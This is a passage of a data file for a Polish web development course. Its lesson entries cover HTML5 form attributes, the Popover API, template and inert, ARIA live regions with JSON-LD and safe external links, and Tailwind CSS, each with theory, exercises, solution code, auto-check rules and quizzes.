          html: '<form class="card">\n  <label for="city">Miasto dostawy</label>\n  <input id="city" name="city" list="city-list" autocomplete="address-level2" placeholder="Wpisz lub wybierz..." />\n  <datalist id="city-list">\n    <option value="Warszawa"></option>\n    <option value="Kraków"></option>\n    <option value="Wrocław"></option>\n  </datalist>\n\n  <label for="zip">Kod pocztowy (00-001)</label>\n  <input id="zip" name="zip" inputmode="numeric" pattern="[0-9]{2}-[0-9]{3}" autocomplete="postal-code" placeholder="00-001" required />\n\n  <p>Koszt dostawy: <output name="shipping">0 PLN</output></p>\n</form>',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; background: #0f172a; color: #f8fafc; }\n.card { max-width: 460px; display: grid; gap: 10px; background: #1e293b; padding: 20px; border-radius: 14px; }\ninput { padding: 10px 12px; border-radius: 8px; border: 1px solid #475569; background: #0f172a; color: #fff; }\noutput { font-weight: 700; color: #38bdf8; }',
          js: 'console.log("Waliduję zaawansowany formularz HTML5...");',
        },
        hints: [
          'Dodaj list="city-list" na polu #city oraz <datalist id="city-list"><option value="Warszawa"></option></datalist>.',
          'Na polu #zip dopisz inputmode="numeric" oraz pattern="[0-9]{2}-[0-9]{3}".',
          'Na dole formularza dodaj <p>Koszt dostawy: <output name="shipping">0 PLN</output></p>.',
        ],
        rules: [
          { id: 'r1', description: 'Dodano listę podpowiedzi <datalist>', ruleType: 'html_tag_exists', target: 'datalist' },
          { id: 'r2', description: 'Użyto mobilnej klawiatury inputmode="numeric"', ruleType: 'html_attr_exists', target: 'inputmode', param: 'numeric' },
          { id: 'r3', description: 'Dodano walidację wzorcem pattern', ruleType: 'html_attr_exists', target: 'pattern' },
          { id: 'r4', description: 'Dodano semantyczny znacznik wyniku <output>', ruleType: 'html_tag_exists', target: 'output' },
        ],
      },
      independentTask: {
        title: 'Dodaj autouzupełnianie kodu 2FA',
        instructions: 'Dopisz w formularzu pole na jednorazowy kod SMS z atrybutami inputmode="numeric" oraz autocomplete="one-time-code".',
        expectedOutcome: 'Na telefonach iOS i Android system podpowie kod prosto z wiadomości SMS.',
        starterHint: 'Wpisz <input inputmode="numeric" autocomplete="one-time-code" />.',
      },
      quiz: [
        {
          id: 'q-h16-1',
          question: 'Czym różni się <input list="..."> z <datalist> od klasycznego <select>?',
          options: [
            '<datalist> podpowiada opcje z listy, ale pozwala też użytkownikowi wpisać dowolną własną wartość',
            '<datalist> blokuje klawiaturę i pozwala tylko na wybór myszką',
            '<datalist> działa wyłącznie z polami typu checkbox',
            'Nie ma żadnej różnicy między nimi',
          ],
          correctAnswer: 0,
          explanation: '<datalist> łączy wygodę autouzupełniania z elastycznością zwykłego pola tekstowego.',
        },
        {
          id: 'q-h16-2',
          question: 'Dlaczego dla kodu pocztowego lub numeru karty często wolimy type="text" + inputmode="numeric" zamiast type="number"?',
          options: [
            'Zachowuje zera wiodące i myślniki, nie pokazuje strzałek inkrementacji, a na telefonie otwiera klawiaturę numeryczną',
            'inputmode="numeric" szyfruje wartość algorytmem AES-256',
            'type="number" nie działa w nowoczesnych przeglądarkach',
            'inputmode automatycznie wysyła formularz metodą POST',
          ],
          correctAnswer: 0,
          explanation: 'Kody pocztowe czy kody SMS to ciągi znaków (np. "00-001"), nie wartości matematyczne — inputmode daje wygodną klawiaturę bez psucia formatu.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Brak zgodności między atrybutem list="..." na <input> a id="..." na <datalist>',
          whyItHappens: 'Podanie atrybutu name zamiast id na elemencie <datalist>.',
          howToFix: 'Atrybut list w <input> musi wskazywać dokładnie ten sam identyfikator, co id w <datalist>.',
          badCode: '<input list="cities" />\n<datalist name="cities"><option value="Gdańsk"></option></datalist>',
          goodCode: '<input list="cities" />\n<datalist id="cities"><option value="Gdańsk"></option></datalist>',
        },
      ],
      practicalTask: {
        title: 'Ulepsz formularz dostawy natywnymi atrybutami UX',
        brief: 'Zastosuj <datalist>, inputmode, pattern i <output>, aby zminimalizować błędy użytkowników na telefonach.',
        steps: ['Podłącz <datalist> do pola miasta', 'Dodaj inputmode="numeric" i pattern na kodzie pocztowym', 'Pokaż wynik w <output>'],
        deliverable: 'Nowoczesny, przyjazny mobilnie formularz HTML5.',
      },
      completionCriteria: ['Poprawne podłączenie <datalist> i <output>', 'Konfiguracja inputmode i pattern oraz zaliczenie quizu'],
    },
    {
      id: 'html-17',
      moduleId: 2,
      moduleTitle: 'HTML5 od Podstaw do Poziomu Zaawansowanego',
      title: 'Nowoczesny HTML bez JS: Popover API (popover), <template> i atrybut inert',
      slug: 'nowoczesny-html-popover-api-template-inert',
      durationMinutes: 25,
      xpReward: 95,
      order: 17,
      summary: 'Poznaj najnowsze standardy HTML używane w produkcyjnych aplikacjach: natywne wyskakujące panele Popover API (popover + popovertarget), szablony DOM (<template>) oraz blokowanie tła atrybutem inert.',
      objectives: [
        'Tworzyć natywne menu i dymki w warstwie Top Layer przy pomocy atrybutów popover oraz popovertarget bez JavaScriptu',
        'Rozumieć działanie nieaktywnych szablonów <template> przygotowanych do wydajnego klonowania w DOM',
        'Blokować interakcję klawiatury i czytników ekranu na nieaktywnej części strony za pomocą atrybutu inert',
      ],
      prerequisites: ['Lekcja 16: Zaawansowane formularze: <datalist>, <output>, pattern, inputmode i autocomplete'],
      theoryMarkdown: `Przez lata stworzenie prostego menu kontekstowego, tooltipa lub powiadomienia wymagało walki z \`z-index: 9999\`, nasłuchiwania kliknięć poza oknem i ręcznego zarządzania klawiszem \`Escape\`. Nowoczesny HTML rozwiązuje te problemy natywnie!

**1. Natywne Popover API (\`popover\` i \`popovertarget\`):**
Wystarczy nadać panelowi atrybut \`popover\` oraz \`id\`, a przyciskowi atrybut \`popovertarget="id-panelu"\`. Przeglądarka automatycznie:
- przenosi otwarty panel na najwyższą warstwę **Top Layer** (nigdy nie zostanie ucięty przez \`overflow: hidden\` ani zasłonięty przez cudzy \`z-index\`),
- obsługuje **light dismiss** (kliknięcie poza panelem lub naciśnięcie \`Esc\` automatycznie go zamyka),
- zamyka inne otwarte popovery typu \`auto\`, więc dwa menu nie nakładają się na siebie.
\`\`\`html
<button popovertarget="help-box">Pokaż skróty</button>
<div id="help-box" popover>
  <p>Naciśnij <strong>Ctrl+K</strong>, aby otworzyć wyszukiwarkę.</p>
</div>
\`\`\`

**2. Szablony DOM (\`<template>\`):**
Treść umieszczona w **\`<template>\`** jest parsowana przez przeglądarkę, ale **nie renderuje się** na ekranie, nie pobiera ukrytych obrazków ani nie uruchamia skryptów, dopóki nie sklonujesz jej w JavaScript (\`tpl.content.cloneNode(true)\`). To idealny sposób na czyste powielanie kart lub wierszy tabeli.

**3. Atrybut logiczny \`inert\`:**
Dodanie \`inert\` do kontenera (np. \`<div inert>\` dla tła pod otwartym panelem bocznym) sprawia, że przeglądarka traktuje całą gałąź jak zamrożoną: nie można w nią kliknąć, nie da się wejść tabulatorem (\`Tab\`), a czytniki ekranu ją pomijają. Jedno słowo zastępuje dziesiątki linijek kodu pułapki fokusu!`,
      codeExamples: [
        {
          title: 'Panel pomocy Popover API bez JS + szablon <template>',
          language: 'html',
          code: `<button type="button" popovertarget="shortcuts-panel">Skróty klawiszowe</button>

<aside id="shortcuts-panel" popover>
  <h3>Przydatne skróty</h3>
  <p>Ctrl+K — szybkie wyszukiwanie, Esc — zamknij panel.</p>
</aside>

<template id="toast-template">
  <div class="toast">Zapisano zmiany</div>
</template>`,
          explanation: 'Przycisk otwiera i zamyka panel #shortcuts-panel bez ani jednej linijki JavaScriptu, a <template> bezpiecznie przechowuje gotowy wzorzec DOM.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Dodaj przycisk wyzwalający', description: 'Utwórz <button popovertarget="info-pop">Otwórz panel</button>.' },
        { step: 2, title: 'Stwórz panel z atrybutem popover', description: 'Dodaj <div id="info-pop" popover>Treść panelu</div> — ID musi pasować do popovertarget.' },
        { step: 3, title: 'Dodaj szablon <template>', description: 'Zdefiniuj nieaktywny szablon <template id="card-tpl"> dla przyszłych kart.' },
      ],
      interactiveExercise: {
        id: 'ex-html-17',
        title: 'Zbuduj natywny panel Popover API i szablon <template>',
        instructions: 'W edytorze dopisz przycisk z atrybutem popovertarget="tip-popover", panel o takim samym id z atrybutem popover oraz szablon <template> przechowujący wzorzec powiadomienia.',
        task: 'Dodaj przycisk z popovertarget, element z atrybutem popover oraz znacznik <template>.',
        starterCode: {
          html: '<section class="demo">\n  <h2>Natywne Popover API</h2>\n  <!-- 👇 DODAJ PRZYCISK Z popovertarget="tip-popover", PANEL Z popover ORAZ <template> -->\n</section>\n',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; background: #0f172a; color: #f8fafc; }\nbutton { background: #0284c7; color: #fff; border: 0; padding: 10px 16px; border-radius: 10px; font-weight: 700; cursor: pointer; }\n[popover] { background: #1e293b; color: #f8fafc; border: 1px solid #38bdf8; border-radius: 14px; padding: 16px 20px; max-width: 320px; }',
          js: 'console.log("Testuję Popover API i <template>...");',
        },
        solutionCode: {
          html: '<section class="demo">\n  <h2>Natywne Popover API</h2>\n  <button type="button" popovertarget="tip-popover">Pokaż wskazówkę</button>\n  <div id="tip-popover" popover>\n    <p>Ten panel działa w warstwie Top Layer bez JavaScriptu!</p>\n  </div>\n  <template id="notice-template">\n    <p class="notice">Gotowy szablon powiadomienia</p>\n  </template>\n</section>',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; background: #0f172a; color: #f8fafc; }\nbutton { background: #0284c7; color: #fff; border: 0; padding: 10px 16px; border-radius: 10px; font-weight: 700; cursor: pointer; }\n[popover] { background: #1e293b; color: #f8fafc; border: 1px solid #38bdf8; border-radius: 14px; padding: 16px 20px; max-width: 320px; }',
          js: 'console.log("Testuję Popover API i <template>...");',
        },
        hints: [
          'Dodaj <button type="button" popovertarget="tip-popover">Pokaż wskazówkę</button>.',
          'Pod przyciskiem dodaj <div id="tip-popover" popover><p>Treść panelu</p></div>.',
          'Dopisz na końcu <template id="notice-template"><p>Wzorzec</p></template> i sprawdź kod!',
        ],
        rules: [
          { id: 'r1', description: 'Dodano przycisk wyzwalający z atrybutem popovertarget', ruleType: 'html_attr_exists', target: 'popovertarget' },
          { id: 'r2', description: 'Dodano panel z natywnym atrybutem popover', ruleType: 'html_attr_exists', target: 'popover' },
          { id: 'r3', description: 'Zdefiniowano szablon DOM w znaczniku <template>', ruleType: 'html_tag_exists', target: 'template' },
        ],
      },
      independentTask: {
        title: 'Dodaj sekcję nieaktywną z atrybutem inert',
        instructions: 'Dopisz obok przycisk w kontenerze <div inert><button>Zablokowany</button></div> i spróbuj w niego kliknąć lub przejść tabulatorem.',
        expectedOutcome: 'Przeglądarka całkowicie ignoruje kliknięcia i fokus wewnątrz kontenera inert.',
        starterHint: 'Wpisz <div inert><button>Zablokowany</button></div>.',
      },
      quiz: [
        {
          id: 'q-h17-1',
          question: 'Co automatycznie zapewnia natywny element z atrybutem popover (tryb auto)?',
          options: [
            'Renderowanie w warstwie Top Layer oraz zamykanie po kliknięciu poza panelem lub naciśnięciu Esc bez pisania JS',
            'Automatyczne zapisywanie danych w bazie SQL',
            'Konwersję dokumentu HTML do pliku PDF',
            'Wymuszenie ręcznego ustawiania z-index: 999999 na każdym elemencie',
          ],
          correctAnswer: 0,
          explanation: 'Popover API przenosi element do Top Layer i wbudowuje obsługę light-dismiss oraz klawisza Escape.',
        },
        {
          id: 'q-h17-2',
          question: 'Jak zachowuje się zawartość umieszczona wewnątrz znacznika <template> po załadowaniu strony?',
          options: [
            'Jest sparsowana, lecz nie wyświetla się na stronie i nie pobiera zasobów dopóki nie zostanie sklonowana do DOM',
            'Wyświetla się natychmiast na samym dole stopki',
            'Jest automatycznie usuwana przez przeglądarkę jako błąd składni',
            'Uruchamia wszystkie skrypty wewnątrz jeszcze przed <head>',
          ],
          correctAnswer: 0,
          explanation: 'Element <template> przechowuje nieaktywny fragment dokumentu (DocumentFragment) gotowy do szybkiego klonowania.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Zapomnienie o dopasowaniu wartości popovertarget do id panelu popover',
          whyItHappens: 'Podanie nazwy klasy CSS zamiast id w atrybucie popovertarget.',
          howToFix: 'popovertarget zawsze wskazuje dokładną wartość atrybutu id bez znaku #.',
          badCode: '<button popovertarget="#menu">Menu</button>\n<div id="menu" popover>Opcje</div>',
          goodCode: '<button popovertarget="menu">Menu</button>\n<div id="menu" popover>Opcje</div>',
        },
      ],
      practicalTask: {
        title: 'Zbuduj menu podpowiedzi bez JavaScriptu',
        brief: 'Połącz popovertarget, popover oraz <template> i przetestuj otwieranie i zamykanie klawiszem Esc w podglądzie.',
        steps: ['Dodaj przycisk popovertarget', 'Dodaj panel z atrybutem popover', 'Zdefiniuj <template>'],
        deliverable: 'Działający panel Top Layer zbudowany czystym HTML.',
      },
      completionCriteria: ['Poprawne użycie popovertarget i popover', 'Dodanie <template> i zaliczenie quizu'],
    },
    {
      id: 'html-18',
      moduleId: 2,
      moduleTitle: 'HTML5 od Podstaw do Poziomu Zaawansowanego',
      title: 'Zaawansowany HTML: ARIA Live Regions, dane strukturalne JSON-LD (Schema.org) i bezpieczeństwo linków',
      slug: 'zaawansowany-html-aria-live-json-ld-seo-bezpieczenstwo',
      durationMinutes: 25,
      xpReward: 100,
      order: 18,
      summary: 'Zwieńczenie modułu HTML na poziomie produkcyjnym: dynamiczne komunikaty dla czytników ekranu (aria-live, aria-expanded), karty społecznościowe Open Graph, dane strukturalne JSON-LD dla Google oraz zabezpieczenie linków zewnętrznych.',
      objectives: [
        'Ogłaszać dynamiczne zmiany stanu (np. zapis formularza) osobom niewidomym przez aria-live="polite" oraz role="status"',
        'Opisywać rozwijane kontrolki stanem aria-expanded oraz powiązaniem aria-controls',
        'Dodawać dane strukturalne Schema.org w <script type="application/ld+json"> i chronić linki zewnętrzne przez rel="noopener noreferrer"',
      ],
      prerequisites: ['Lekcja 17: Nowoczesny HTML bez JS: Popover API (popover), <template> i atrybut inert'],
      theoryMarkdown: `Ostatnia lekcja modułu HTML łączy trzy filary stron klasy produkcyjnej: **zaawansowaną dostępność (WAI-ARIA)**, **techniczne SEO nowej generacji (JSON-LD)** oraz **bezpieczeństwo w przeglądarce**.

**1. WAI-ARIA — pierwsza zasada i regiony dynamiczne (\`aria-live\`):**
Pierwsza zasada ARIA brzmi: *„Jeśli istnieje natywny znacznik HTML (\`<button>\`, \`<nav>\`, \`<dialog>\`), użyj go zamiast doklejać role do \`<div>\`”*. ARIA używamy tam, gdzie sam HTML nie wystarcza — np. przy dynamicznych powiadomieniach:
- **\`role="status"\` i \`aria-live="polite"\`**: gdy JavaScript wpisze komunikat *„Zapisano profil”*, czytnik ekranu przeczyta go spokojnie po dokończeniu bieżącego zdania (dla pilnych błędów używamy \`role="alert"\` / \`aria-live="assertive"\`).
- **\`aria-expanded="false"\` i \`aria-controls="panel-id"\`**: informują czytnik ekranu, czy przycisk sterujący otworzył powiązany panel.

**2. Techniczne SEO: Canonical, Open Graph i JSON-LD (Schema.org):**
Wyszukiwarki i komunikatory (Messenger, LinkedIn, Slack) czytają ustrukturyzowane metadane:
- \`<link rel="canonical" href="https://twojadomena.pl/artykul" />\` — wskazuje Google jedyny główny adres, unikając kary za duplikację treści.
- \`<meta property="og:title" content="..." />\` — ustawia tytuł i opis karty podglądu po wklejeniu linku w social mediach.
- **\`<script type="application/ld+json">\`** — przekazuje wyszukiwarce czysty JSON w standardzie **Schema.org** (np. \`Course\`, \`Article\`, \`FAQPage\`), co pozwala wyświetlać bogate wyniki (*Rich Snippets*) w Google!

**3. Bezpieczeństwo linków zewnętrznych:**
Przy każdym linku otwieranym w nowej karcie (\`target="_blank"\`) warto dopisać **\`rel="noopener noreferrer"\`**, aby otwarta strona zewnętrzna nie miała dostępu do obiektu \`window.opener\` ani nagłówka Referer.`,
      codeExamples: [
        {
          title: 'Dostępny region statusu ARIA + dane strukturalne JSON-LD i bezpieczny link',
          language: 'html',
          code: `<div role="status" aria-live="polite">
  Zapisano postęp lekcji!
</div>

<a href="https://developer.mozilla.org" target="_blank" rel="noopener noreferrer">
  Dokumentacja MDN
</a>

<script type="application/ld+json">
{
  "@context": "https://schema.org",
  "@type": "Course",
  "name": "Zaawansowany HTML5"
}
</script>`,
          explanation: 'aria-live="polite" powiadamia czytniki ekranu o zmianach statusu, rel="noopener noreferrer" zabezpiecza nową kartę, a JSON-LD opisuje kurs dla wyszukiwarki Google.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Dodaj region statusu ARIA', description: 'Utwórz kontener z atrybutami role="status" oraz aria-live="polite".' },
        { step: 2, title: 'Zabezpiecz link zewnętrzny', description: 'Dodaj atrybut rel="noopener noreferrer" przy linku target="_blank".' },
        { step: 3, title: 'Dodaj blok JSON-LD', description: 'Wstaw znacznik <script type="application/ld+json"> z danymi Schema.org.' },
      ],
      interactiveExercise: {
        id: 'ex-html-18',
        title: 'Wdróż ARIA Live Region, bezpieczny link i dane JSON-LD',
        instructions: 'Uzupełnij sekcję artykułu: dodaj powiadomienie statusu z atrybutami role="status" i aria-live="polite", dopisz rel="noopener noreferrer" do zewnętrznego linku oraz umieść blok <script type="application/ld+json"> ze schematem Schema.org.',
        task: 'Dodaj aria-live="polite", rel="noopener noreferrer" oraz <script type="application/ld+json">.',
        starterCode: {
          html: '<article class="post">\n  <h1>Przewodnik po nowoczesnym HTML5</h1>\n  <a href="https://web.dev" target="_blank">Czytaj na web.dev</a>\n  <!-- 👇 DODAJ <div role="status" aria-live="polite">, rel="noopener noreferrer" ORAZ <script type="application/ld+json"> -->\n</article>\n',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; background: #0f172a; color: #f8fafc; }\n.post { max-width: 560px; display: grid; gap: 14px; }\na { color: #38bdf8; }\n[role="status"] { padding: 10px 14px; border-radius: 10px; background: #064e3b; color: #a7f3d0; font-size: 0.9rem; }',
          js: 'console.log("Audyt dostępności ARIA i SEO JSON-LD...");',
        },
        solutionCode: {
          html: '<article class="post">\n  <h1>Przewodnik po nowoczesnym HTML5</h1>\n  <div role="status" aria-live="polite">Artykuł gotowy do publikacji.</div>\n  <a href="https://web.dev" target="_blank" rel="noopener noreferrer">Czytaj na web.dev</a>\n  <script type="application/ld+json">\n  {\n    "@context": "https://schema.org",\n    "@type": "Article",\n    "headline": "Przewodnik po nowoczesnym HTML5"\n  }\n  </script>\n</article>',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; background: #0f172a; color: #f8fafc; }\n.post { max-width: 560px; display: grid; gap: 14px; }\na { color: #38bdf8; }\n[role="status"] { padding: 10px 14px; border-radius: 10px; background: #064e3b; color: #a7f3d0; font-size: 0.9rem; }',
          js: 'console.log("Audyt dostępności ARIA i SEO JSON-LD...");',
        },
        hints: [
          'Dodaj <div role="status" aria-live="polite">Artykuł gotowy do publikacji.</div>.',
          'W znaczniku <a> dopisz rel="noopener noreferrer".',
          'Na dole dodaj <script type="application/ld+json">{"@context":"https://schema.org","@type":"Article"}</script>.',
        ],
        rules: [
          { id: 'r1', description: 'Dodano region dynamiczny aria-live="polite"', ruleType: 'html_attr_exists', target: 'aria-live', param: 'polite' },
          { id: 'r2', description: 'Zabezpieczono link zewnętrzny przez rel="noopener noreferrer"', ruleType: 'html_attr_exists', target: 'rel', param: 'noopener noreferrer' },
          { id: 'r3', description: 'Dodano blok danych strukturalnych type="application/ld+json"', ruleType: 'html_attr_exists', target: 'type', param: 'application/ld+json' },
        ],
      },
      independentTask: {
        title: 'Dodaj przycisk z aria-expanded',
        instructions: 'Dopisz przycisk <button aria-expanded="false" aria-controls="toc">Spis treści</button>, aby czytniki ekranu znały stan rozwijanego menu.',
        expectedOutcome: 'Kontrolka przekazuje stan rozwinięcia i ID kontrolowanego panelu.',
        starterHint: 'Użyj atrybutów aria-expanded="false" i aria-controls="toc".',
      },
      quiz: [
        {
          id: 'q-h18-1',
          question: 'Do czego służy atrybut aria-live="polite" na kontenerze powiadomienia statusu?',
          options: [
            'Nakazuje czytnikowi ekranu przeczytać dynamicznie wstawioną wiadomość po zakończeniu bieżącej kwestii',
            'Automatycznie odświeża całą stronę co 5 sekund',
            'Ukrywa element przed wszystkimi użytkownikami',
            'Zamienia div w znacznik formularza',
          ],
          correctAnswer: 0,
          explanation: 'Regiony aria-live="polite" ogłaszają aktualizacje (np. „Zapisano zmiany”) bez agresywnego przerywania użytkownikowi.',
        },
        {
          id: 'q-h18-2',
          question: 'Jaką rolę pełni blok <script type="application/ld+json"> na stronie internetowej?',
          options: [
            'Przekazuje wyszukiwarkom ustrukturyzowane dane Schema.org (JSON-LD) na potrzeby rozszerzonych wyników Google',
            'Wykonuje kod JavaScript szybciej niż zwykły <script>',
            'Służy do ładowania arkuszy stylów Tailwind CSS',
            'Blokuje indeksowanie strony przez roboty Google',
          ],
          correctAnswer: 0,
          explanation: 'Przeglądarka nie uruchamia bloku application/ld+json jako JS — służy on robotom wyszukiwarek do zrozumienia encji (artykułu, kursu, FAQ).',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Używanie <div role="button"> zamiast natywnego <button>',
          whyItHappens: 'Zbyt szybkie sięganie po ARIA bez znajomości pierwszej zasady WAI-ARIA.',
          howToFix: 'Natywny <button> daje obsługę klawiszy Enter/Spacja i fokusu za darmo — ARIA dodawaj tylko tam, gdzie HTML nie ma własnego elementu.',
          badCode: '<div role="button" onclick="save()">Zapisz</div>',
          goodCode: '<button type="button" onclick="save()">Zapisz</button>',
        },
      ],
      practicalTask: {
        title: 'Zastosuj standardy produkcyjne ARIA i JSON-LD',
        brief: 'Zabezpiecz linki zewnętrzne, dodaj dostępny status aria-live oraz dane strukturalne Schema.org.',
        steps: ['Dodaj role="status" i aria-live="polite"', 'Dodaj rel="noopener noreferrer"', 'Dodaj blok <script type="application/ld+json">'],
        deliverable: 'Gotowy do wdrożenia fragment artykułu zgodny z WCAG i technicznym SEO.',
      },
      completionCriteria: ['Poprawne użycie aria-live, rel bezpieczeństwa i JSON-LD', 'Zaliczenie quizu końcowego'],
    },
  ],

  // Module 3 (CSS): 9th lesson — Tailwind CSS & Utility-First Architecture
  3: [
    {
      id: 'css-9',
      moduleId: 3,
      moduleTitle: 'CSS — Nowoczesne Stylowanie i Układy',
      title: 'Tailwind CSS i Architektura Utility-First: Systemy Designu i Dark Mode',
      slug: 'tailwind-css-utility-first-dark-mode',
      durationMinutes: 45,
      xpReward: 80,
      order: 9,
      summary: 'Poznaj podejście Utility-First w Tailwind CSS: budowanie responsywnych interfejsów z klas narzędziowych, stany interaktywne (hover:, focus-visible:), breakpointy (sm:, md:, lg:) oraz obsługa ciemnego motywu (dark:).',
      objectives: [
        'Zrozumieć przewagę klas atomowych (Utility-First) nad tradycyjnymi arkuszami BEM w komponentach React',
        'Stosować responsywne prefiksy sm:, md:, lg: oraz stany hover:, focus-visible: i active:',
        'Projektować spójne skale odstępów (p-4, gap-6), zaokrągleń (rounded-xl) i kontrastu w trybie ciemnym',
      ],
      prerequisites: ['Flexbox i CSS Grid', 'Zmienne CSS i Media Queries'],
      theoryMarkdown: `Pisanie tradycyjnych arkuszy CSS w dużych aplikacjach często prowadzi do dwóch uciążliwych problemów: rosnącego pliku martwych stylów (programiści boją się usuwać stare klasy, żeby nic nie zepsuć w innym widoku) oraz ciągłego wymyślania nazw typu \`.user-profile-header-inner-wrapper\`.

**1. Filozofia Utility-First (Tailwind CSS):**
Zamiast tworzyć osobne klasy semantyczne dla każdego pudełka w oddzielnym pliku CSS, w **Tailwind CSS** składasz wygląd bezpośrednio w kodzie HTML/JSX za pomocą małych, jednozadaniowych klas narzędziowych opartych na spójnym systemie projektowym (*Design System*):
- **Układ i odstępy:** \`flex items-center justify-between gap-4 p-6\` (odstępy wynikają ze stałej skali co \`0.25rem\`, czyli \`4px\`).
- **Typografia i kolory:** \`text-sm font-semibold text-slate-100 bg-slate-900\`.
- **Obramowania, zaokrąglenia i płynne przejścia:** \`rounded-2xl border border-slate-800 shadow-xl transition-all\`.

**2. Modyfikatory stanów, dostępności i ciemnego motywu:**
Każdą klasę narzędziową możesz poprzedzić prefiksem warunku, bez pisania ani jednej linijki selektorów w osobnym pliku:
- \`hover:bg-indigo-500\` i \`active:scale-95\` — natychmiastowy feedback wizualny po najechaniu lub kliknięciu.
- \`focus-visible:ring-2\` — wyraźna obwódka wyłącznie dla nawigacji z klawiatury (idealna dostępność WCAG).
- \`dark:bg-slate-950\` — wbudowane wsparcie dla motywu ciemnego.

**3. Podejście Mobile-First i kompilacja JIT (*Just-In-Time*):**
Prefiksy breakpointów (\`sm:\` 640px, \`md:\` 768px, \`lg:\` 1024px) działają zawsze od mniejszych ekranów w górę (\`min-width\`): np. \`grid-cols-1 md:grid-cols-3\` tworzy 1 kolumnę na smartfonie i 3 na tablecie/desktopie. W dodatku silnik Tailwind skanuje Twój kod w trakcie budowania i do finalnego pliku CSS trafiają **wyłącznie** te klasy, których faktycznie użyłeś!`,
      codeExamples: [
        {
          title: 'Komponent karty w Tailwind CSS z obsługą stanów i responsywności',
          language: 'html',
          code: `<article class="rounded-2xl border border-slate-800 bg-slate-900 p-6 transition-all hover:border-indigo-500">
  <div class="flex items-center justify-between gap-4">
    <h3 class="text-lg font-bold text-white">Architektura Utility-First</h3>
    <span class="text-xs font-mono text-indigo-400">Tailwind v4</span>
  </div>
  <p class="mt-2 text-sm text-slate-300">Zero martwego CSS — kompilator generuje tylko użyte klasy.</p>
</article>`,
          explanation: 'Kompilator JIT (Just-In-Time) skanuje pliki projektu i dołącza do paczki produkcyjnej wyłącznie te klasy, które faktycznie wystąpiły w kodzie.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Zacznij od układu bazowego (Mobile)', description: 'Użyj flex-col lub grid-cols-1 dla ekranu telefonu.' },
        { step: 2, title: 'Dodaj breakpointy dla większych ekranów', description: 'Dopisz sm:flex-row lub lg:grid-cols-3.' },
        { step: 3, title: 'Zadbaj o stany interaktywne', description: 'Dodaj hover: oraz focus-visible: dla każdego przycisku i linku.' },
      ],
      interactiveExercise: {
        id: 'ex-css-9',
        title: 'Karta produktu w stylu Utility-First',
        instructions: 'Utwórz kontener <div class="tw-card flex items-center justify-between"> zawierający tytuł <h3>Pakiet Full Stack</h3> oraz przycisk <button class="tw-btn">Wybierz plan</button>. W CSS zdefiniuj dla .tw-btn właściwość border-radius: 12px;.',
        task: 'Zbuduj strukturę karty z klasami narzędziowymi i ostyluj przycisk .tw-btn.',
        starterCode: {
          html: '<!-- Stwórz kartę tw-card poniżej -->\n',
          css: '.tw-card {\n  display: flex;\n  align-items: center;\n  justify-content: space-between;\n  padding: 16px;\n  background: #0f172a;\n  color: #f8fafc;\n  border: 1px solid #334155;\n}\n/* Dodaj border-radius: 12px dla .tw-btn */\n.tw-btn {\n  background: #4f46e5;\n  color: white;\n  padding: 8px 16px;\n}',
          js: 'console.log("System Utility-First załadowany.");',
        },
        solutionCode: {
          html: '<div class="tw-card flex items-center justify-between">\n  <h3>Pakiet Full Stack</h3>\n  <button class="tw-btn">Wybierz plan</button>\n</div>',
          css: '.tw-card {\n  display: flex;\n  align-items: center;\n  justify-content: space-between;\n  padding: 16px;\n  background: #0f172a;\n  color: #f8fafc;\n  border: 1px solid #334155;\n}\n.tw-btn {\n  background: #4f46e5;\n  color: white;\n  padding: 8px 16px;\n  border-radius: 12px;\n}',
          js: 'console.log("System Utility-First załadowany.");',
        },
        hints: [
          'Dodaj <div class="tw-card flex items-center justify-between">.',
          'Wewnątrz umieść <h3>Pakiet Full Stack</h3> oraz <button class="tw-btn">Wybierz plan</button>.',
          'W zakładce CSS dopisz border-radius: 12px; wewnątrz .tw-btn.',
        ],
        rules: [
          { id: 'r1', description: 'Kontener posiada klasę tw-card', ruleType: 'html_contains', target: 'tw-card' },
          { id: 'r2', description: 'Nagłówek Pakiet Full Stack obecny', ruleType: 'html_contains', target: 'Pakiet Full Stack' },
          { id: 'r3', description: 'Styl border-radius: 12px w CSS', ruleType: 'css_contains', target: 'border-radius: 12px' },
        ],
      },
      independentTask: {
        title: 'Responsywny pasek nawigacji w Tailwind',
        instructions: 'Zbuduj pasek nawigacji ukrywający linki na telefonie (hidden md:flex) i pokazujący je na ekranie desktopowym.',
        expectedOutcome: 'Czysty, responsywny układ bez pisania własnych @media queries.',
        starterHint: 'Użyj kombinacji klas hidden md:flex items-center gap-6.',
      },
      quiz: [
        {
          id: 'q-css9-1',
          question: 'Co oznacza klasa "md:grid-cols-3" w podejściu Mobile-First w Tailwind CSS?',
          options: [
            'Układ ma 3 kolumny na ekranach średnich (od 768px) oraz większych',
            'Układ ma 3 kolumny wyłącznie na telefonach komórkowych',
            'Układ tworzy 3 wiersze zamiast kolumn',
            'Klasa działa tylko po najechaniu myszką',
          ],
          correctAnswer: 0,
          explanation: 'W Tailwind CSS prefiksy sm:, md:, lg: działają w oparciu o min-width (Mobile-First).',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Pisanie @media (max-width) razem z klasami Mobile-First',
          whyItHappens: 'Przyzwyczajenie do stylowania od desktopu w dół.',
          howToFix: 'Klasy bez prefiksu (np. grid-cols-1) definiują widok mobilny, a prefiksy md: i lg: rozszerzają układ na większe ekrany.',
          badCode: '<div class="grid-cols-3 sm:grid-cols-1">',
          goodCode: '<div class="grid-cols-1 md:grid-cols-3">',
        },
      ],
      practicalTask: {
        title: 'Karta cennika SaaS w Tailwind CSS',
        brief: 'Stwórz komponent cennika z wyróżnionym planem PRO i przyciskiem CTA.',
        steps: ['Utwórz siatkę grid-cols-1 md:grid-cols-2 gap-6', 'Dodaj obramowanie i cień', 'Dodaj efekt hover na przycisku'],
        deliverable: 'Komponent gotowy do osadzenia w aplikacji React.',
      },
